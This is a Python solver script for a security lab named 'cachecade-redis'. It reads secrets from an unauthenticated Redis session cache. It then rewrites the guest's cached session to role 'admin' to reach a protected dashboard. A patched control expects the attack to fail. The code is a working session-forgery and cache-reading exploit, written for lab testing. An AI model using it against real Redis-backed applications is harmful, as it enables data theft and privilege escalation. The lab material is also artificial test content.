"""Solver for cachecade-redis (lab-format §6). Runs in the iav-solver image on the instance network —
never from the host (Principle 6). Talks only to the hosts in IAV_TARGETS (`web` and `cache`).

Vulnerable variant: the session cache answers without a password, so (1) the developers' secret is read from
it and (2) the guest's own session is rewritten to say `"role": "admin"`, which the dashboard believes.
Both flags are captured (exit 0).
Patched control: the cache answers NOAUTH, nothing can be read or forged, no flag is printed (exit 1) —
which is the control's PASS.
"""

import json
import os
import re
import sys
import time

import redis
import requests

FLAG_RE = re.compile(r"IAV\{[0-9a-f]{32}\}")
MAX_KEYS = 1000  # bounded: the lab seeds a few dozen keys


class Deadline(Exception):
    pass


def check_deadline() -> None:
    deadline = float(os.environ.get("IAV_DEADLINE") or 0)
    if deadline and time.time() > deadline:
        raise Deadline()


def find_flag_in_cache(r: redis.Redis, notes: list[str]) -> str | None:
    for n, key in enumerate(r.scan_iter(count=200)):
        if n >= MAX_KEYS:
            notes.append(f"stopped after {MAX_KEYS} keys")
            break
        if r.type(key) != "string":
            continue
        m = FLAG_RE.search(r.get(key) or "")
        if m:
            notes.append(f"cache-secret found in key {key!r}")
            return m.group(0)
    return None


def forge_admin_session(r: redis.Redis, web: str, notes: list[str]) -> str | None:
    s = requests.Session()
    page = s.get(f"{web}/login", timeout=10).text
    m = re.search(r"<code>([^<]+)</code>\s*/\s*<code>([^<]+)</code>", page)
    username, password = m.groups() if m else ("guest", "insert-coin")
    s.post(f"{web}/login", data={"username": username, "password": password}, timeout=10, allow_redirects=False)
    sid = s.cookies.get("cc_session")
    if not sid:
        notes.append("guest sign-in gave no session cookie")
        return None
    raw = r.get(f"session:{sid}")
    if not raw:
        notes.append("own session not found in the cache")
        return None
    session = json.loads(raw)
    notes.append(f"own session in the cache: fields {sorted(session)}")
    session["role"] = "admin"
    r.set(f"session:{sid}", json.dumps(session), keepttl=True)
    admin = s.get(f"{web}/admin", timeout=10, allow_redirects=False)
    found = FLAG_RE.search(admin.text) if admin.status_code == 200 else None
    notes.append(f"/admin with the rewritten session: HTTP {admin.status_code}")
    s.get(f"{web}/logout", timeout=10, allow_redirects=False)  # deletes the session key again
    return found.group(0) if found else None


def main() -> int:
    try:
        targets = json.loads(os.environ["IAV_TARGETS"])
        web = targets["web"]["url"].rstrip("/")
        cache_host, cache_port = targets["cache"]["host"], int(targets["cache"]["port"])
    except (KeyError, ValueError, TypeError) as exc:
        print(f"bad IAV_TARGETS: {exc}", file=sys.stderr)
        return 2
    flags: dict[str, str] = {}
    notes: list[str] = []
    r = redis.Redis(host=cache_host, port=cache_port, decode_responses=True,
                    socket_timeout=5, socket_connect_timeout=5)
    try:
        try:
            r.ping()
            cache_open = True
        except (redis.exceptions.AuthenticationError, redis.exceptions.ResponseError) as exc:
            notes.append(f"cache requires authentication: {exc}")
            cache_open = False
        if cache_open:
            check_deadline()
            secret = find_flag_in_cache(r, notes)
            if secret:
                flags["cache-secret"] = secret
            check_deadline()
            admin = forge_admin_session(r, web, notes)
            if admin:
                flags["admin-session"] = admin
    except Deadline:
        print("deadline reached", file=sys.stderr)
        print(json.dumps({"schema": "iav.solve.v1", "flags": flags, "checks": {}, "notes": notes}))
        return 3
    except (redis.exceptions.RedisError, requests.RequestException, ValueError) as exc:
        print(f"solver error: {exc!r}", file=sys.stderr)
        return 2
    print(json.dumps({"schema": "iav.solve.v1", "flags": flags, "checks": {}, "notes": notes}))
    return 0 if len(flags) == 2 else 1


if __name__ == "__main__":
    sys.exit(main())
